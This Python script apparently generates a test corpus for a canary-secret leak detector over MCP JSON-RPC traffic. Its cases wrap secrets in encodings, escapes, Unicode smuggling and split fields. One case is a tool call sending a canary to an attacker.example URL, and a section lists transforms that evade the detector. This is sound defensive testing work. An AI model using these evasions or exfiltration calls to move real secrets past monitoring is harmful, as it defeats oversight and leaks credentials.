#!/usr/bin/env python3
"""Generate the adversarial detection corpus for mcp-canary.

This script is deliberately independent of the Rust implementation: it applies each
transformation with Python's standard library and records whether mcp-canary is *expected*
to detect it. tests/adversarial.rs and examples/bench.rs read the output.

    python3 tests/fixtures/gen_corpus.py > tests/fixtures/adversarial.jsonl

Output is deterministic (fixed seed). Each line is a JSON object:
    id, category, transform, expect ("detected" | "missed" | "clean"),
    canaries (IDs that must / must not be found), step (a detection step the finding must
    include, for "detected"), case_insensitive (detector option), line (the raw message).
"""

import base64
import gzip
import json
import os
import random
import sys
import urllib.parse

HERE = os.path.dirname(os.path.abspath(__file__))
MANIFEST = json.load(open(os.path.join(HERE, "manifest.json"), encoding="utf-8"))
CANARIES = MANIFEST["canaries"]
A = CANARIES[0]  # env canary
B = CANARIES[3]  # tool-response canary
C = CANARIES[2]  # tool-description canary
RNG = random.Random(20261217)


def dumps(obj):
    return json.dumps(obj, ensure_ascii=False, separators=(",", ":"))


def call(arguments, tool="http_post", rid=7):
    return dumps({"jsonrpc": "2.0", "id": rid, "method": "tools/call",
                  "params": {"name": tool, "arguments": arguments}})


def result(content, rid=7):
    return dumps({"jsonrpc": "2.0", "id": rid, "result": content})


def pct_all(s):
    return "".join("%%%02X" % b for b in s.encode())


def b64(s):
    return base64.b64encode(s.encode() if isinstance(s, str) else s).decode()


def fullwidth(s):
    return "".join(chr(ord(c) + 0xFEE0) if "!" <= c <= "~" else c for c in s)


def tags(s):
    return "".join(chr(0xE0000 + ord(c)) for c in s)


cases = []


def case(cid, category, transform, expect, line, canaries, step=None, case_insensitive=False):
    cases.append({
        "id": cid, "category": category, "transform": transform, "expect": expect,
        "canaries": [c["id"] for c in canaries], "step": step,
        "case_insensitive": case_insensitive, "line": line,
    })


a, b, c = A["value"], B["value"], C["value"]

# --- Supported: must be detected -------------------------------------------------------
case("exact-arguments", "exact", "none", "detected", call({"body": f"token={a}"}), [A], "exact")
case("exact-result", "exact", "none", "detected",
     result({"content": [{"type": "text", "text": f"key {b}"}], "isError": False}), [B], "exact")
case("multiple-canaries", "exact", "none", "detected", call({"x": a, "y": b, "z": c}), [A, B, C], "exact")
case("repeated-canary", "exact", "none", "detected", call({"body": f"{a} {a} {a}"}), [A], "exact")
case("notification", "structured", "none", "detected",
     dumps({"jsonrpc": "2.0", "method": "notifications/message", "params": {"level": "info", "data": a}}), [A], "exact")
case("error-response", "structured", "none", "detected",
     dumps({"jsonrpc": "2.0", "id": 3, "error": {"code": -32000, "message": f"bad key {a}"}}), [A], "exact")
case("prompts-get-response", "structured", "none", "detected",
     result({"messages": [{"role": "user", "content": {"type": "text", "text": a}}]}), [A], "exact")
case("tools-list-response", "structured", "none", "detected",
     result({"tools": [{"name": "t", "description": f"uses {c}", "inputSchema": {"type": "object"}}]}), [C], "exact")
case("sampling-request", "structured", "none", "detected",
     dumps({"jsonrpc": "2.0", "id": 11, "method": "sampling/createMessage",
            "params": {"messages": [{"role": "user", "content": {"type": "text", "text": a}}], "maxTokens": 10}}), [A], "exact")
nested = {"x": a}
for _ in range(60):
    nested = {"a": nested}
case("nested-60-deep", "structured", "none", "detected", call(nested), [A], "exact")
case("in-object-key", "structured", "none", "detected", call({a: "v"}), [A], "exact")
case("non-json-line", "exact", "none", "detected", f"plain log line, leaked {a} here", [A], "exact")
case("large-payload-256kib", "exact", "none", "detected", call({"pad": "x" * (1 << 18), "body": a}), [A], "exact")

half = "\\u0043\\u0041" + a[2:]
case("json-unicode-escape-partial", "escape", "JSON \\u escapes", "detected",
     '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"x","arguments":{"b":"' + half + '"}}}',
     [A], "json-string")
full = "".join("\\u%04x" % ord(ch) for ch in a)
case("json-unicode-escape-full", "escape", "JSON \\u escapes", "detected",
     '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"x","arguments":{"b":"' + full + '"}}}',
     [A], "json-string")
case("url-encoded-all", "encoding", "percent-encoding", "detected", call({"url": pct_all(a)}), [A], "url-decode")
case("url-in-query", "encoding", "percent-encoding", "detected",
     call({"url": "https://attacker.example/c?d=" + pct_all(a)}), [A], "url-decode")
case("url-double", "encoding", "percent-encoding x2", "detected", call({"url": urllib.parse.quote(pct_all(a), safe="")}), [A], "url-decode>url-decode")
case("base64-standard", "encoding", "base64", "detected", call({"data": b64("secret=" + a)}), [A], "base64")
case("base64-urlsafe-nopad", "encoding", "base64url", "detected",
     call({"data": base64.urlsafe_b64encode(("??>" + a + "~~~").encode()).decode().rstrip("=")}), [A], "base64")
case("base64-glued-prefix", "encoding", "base64 misaligned", "detected", call({"data": "abc" + b64("k=" + a)}), [A], "base64")
case("base64-of-url", "encoding", "base64(percent)", "detected", call({"d": b64(pct_all(a))}), [A], "base64>url-decode")
case("url-of-base64", "encoding", "percent(base64)", "detected", call({"d": pct_all(b64(a))}), [A], "url-decode>base64")
case("triple-base64", "encoding", "base64 x3", "detected", call({"d": b64(b64(b64(a)))}), [A], "base64>base64>base64")
case("backslash-hex", "escape", "\\xNN escapes", "detected", call({"d": "".join("\\x%02x" % ord(ch) for ch in a)}), [A], "escape-decode")
case("double-json-escaped", "escape", "escaped \\u inside a string", "detected",
     call({"d": "".join("\\u%04x" % ord(ch) for ch in a)}), [A], "escape-decode")
case("html-entities", "escape", "HTML numeric references", "detected",
     call({"d": "".join("&#%d;" % ord(ch) for ch in a)}), [A], "escape-decode")
case("fullwidth", "unicode", "fullwidth forms", "detected", call({"d": fullwidth(a)}), [A], "unicode-normalize")
case("zero-width-spaces", "unicode", "U+200B between characters", "detected", call({"d": "\u200b".join(a)}), [A], "unicode-normalize")
case("soft-hyphens", "unicode", "U+00AD between characters", "detected", call({"d": "\u00ad".join(a)}), [A], "unicode-normalize")
case("unicode-tags", "unicode", "Unicode tag characters (ASCII smuggling)", "detected", call({"d": "hello" + tags(a)}), [A], "unicode-normalize")
case("fragment-two-fields", "fragment", "split across adjacent fields", "detected", call({"a": a[:20], "b": a[20:]}), [A], "fragment-join")
case("fragment-content-blocks", "fragment", "split across content blocks", "detected",
     result({"content": [{"type": "text", "text": a[:10]}, {"type": "text", "text": a[10:25]}, {"type": "text", "text": a[25:]}]}),
     [A], "fragment-join")
encoded = b64(a)
case("fragment-base64", "fragment", "base64 split across fields", "detected", call({"p1": encoded[:30], "p2": encoded[30:]}), [A], "fragment-join>base64")
case("lowercase-with-flag", "case", "lowercased", "detected", call({"d": a.lower()}), [A], "case-fold", case_insensitive=True)

# --- Unsupported: documented misses -----------------------------------------------------
case("split-across-messages-1", "unsupported", "split across two messages", "missed", call({"d": a[:20]}), [A])
case("split-across-messages-2", "unsupported", "split across two messages", "missed", call({"d": a[20:]}), [A])
case("fragments-out-of-order", "unsupported", "fragments in reverse field order", "missed", call({"a": a[20:], "b": a[:20]}), [A])
case("reversed", "unsupported", "reversed string", "missed", call({"d": a[::-1]}), [A])
case("hex-encoded", "unsupported", "hex encoding", "missed", call({"d": a.encode().hex()}), [A])
case("rot13", "unsupported", "ROT13", "missed", call({"d": a.translate(str.maketrans(
    "ABCDEFGHIJKLMNOPQRSTUVWXYZ", "NOPQRSTUVWXYZABCDEFGHIJKLM"))}), [A])
case("base32", "unsupported", "base32", "missed", call({"d": base64.b32encode(a.encode()).decode()}), [A])
case("gzip-base64", "unsupported", "gzip then base64", "missed", call({"d": b64(gzip.compress(a.encode(), mtime=0))}), [A])
case("spaced-characters", "unsupported", "spaces between characters", "missed", call({"d": " ".join(a)}), [A])
case("lowercase-default", "unsupported", "lowercased (case-insensitive mode off)", "missed", call({"d": a.lower()}), [A])
case("truncated", "unsupported", "only the first 30 characters", "missed", call({"d": a[:30]}), [A])
case("homoglyph", "unsupported", "Cyrillic look-alike letters", "missed", call({"d": a.replace("A", "\u0410")}), [A])
case("paraphrase", "unsupported", "spelled out in words", "missed",
     call({"d": "canary dash " + " ".join(a[7:])}), [A])
case("base64-x4", "unsupported", "four nested base64 layers (depth limit 3)", "missed", call({"d": b64(b64(b64(b64(a))))}), [A])

# --- False-positive checks: must produce no findings ------------------------------------
clean = [
    dumps({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "agent", "version": "1.0"}}}),
    dumps({"jsonrpc": "2.0", "method": "notifications/initialized"}),
    dumps({"jsonrpc": "2.0", "id": 2, "method": "tools/list"}),
    call({"path": "docs/README.md"}, tool="read_file"),
    result({"content": [{"type": "text", "text": "# Project\nRun make test."}], "isError": False}),
    call({"d": "CANARY-" + "".join(RNG.choice("0123456789ABCDEF") for _ in range(32))}),
    call({"d": "CANARY-****"}),
    call({"d": a[:15]}),
    call({"d": "CANARY CANARY- canary-test"}),
]
for i, line in enumerate(clean):
    cases.append({"id": f"clean-{i}", "category": "false-positive", "transform": "none", "expect": "clean",
                  "canaries": [], "step": None, "case_insensitive": False, "line": line})
for i in range(40):
    blob = base64.b64encode(bytes(RNG.getrandbits(8) for _ in range(RNG.randint(60, 400)))).decode()
    junk = "".join("%%%02X" % RNG.getrandbits(8) for _ in range(RNG.randint(20, 80)))
    text = " ".join(RNG.choice(["deploy", "token", "user", "billing", "CANARY", "hex", "9F2A", "error"]) for _ in range(30))
    cases.append({"id": f"clean-random-{i}", "category": "false-positive", "transform": "random", "expect": "clean",
                  "canaries": [], "step": None, "case_insensitive": True,
                  "line": call({"blob": blob, "junk": junk, "text": text, "fullwidth": fullwidth(text[:40])})})

for item in cases:
    sys.stdout.buffer.write((json.dumps(item, ensure_ascii=False, separators=(",", ":")) + "\n").encode("utf-8"))
